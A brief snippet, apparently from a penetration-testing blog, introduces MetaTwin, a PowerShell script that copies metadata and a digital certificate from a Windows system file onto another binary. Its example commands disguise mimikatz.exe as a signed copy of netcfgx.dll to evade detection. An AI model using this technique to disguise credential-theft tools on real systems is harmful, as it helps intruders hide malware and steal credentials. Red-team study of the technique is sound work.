MetaTwin is a PowerShell script which can copy metadata details and the digital certificate from a native Windows file into another binary.

**Commands:**
```
PS C:\metatwin> Import-Module .\metatwin.ps1
PS C:\metatwin> Invoke-MetaTwin -Source C:\Windows\System32\netcfgx.dll -Target .\mimikatz.exe -Sign
```
![](https://pentestlab.files.wordpress.com/2017/10/metatwin.png?w=768)


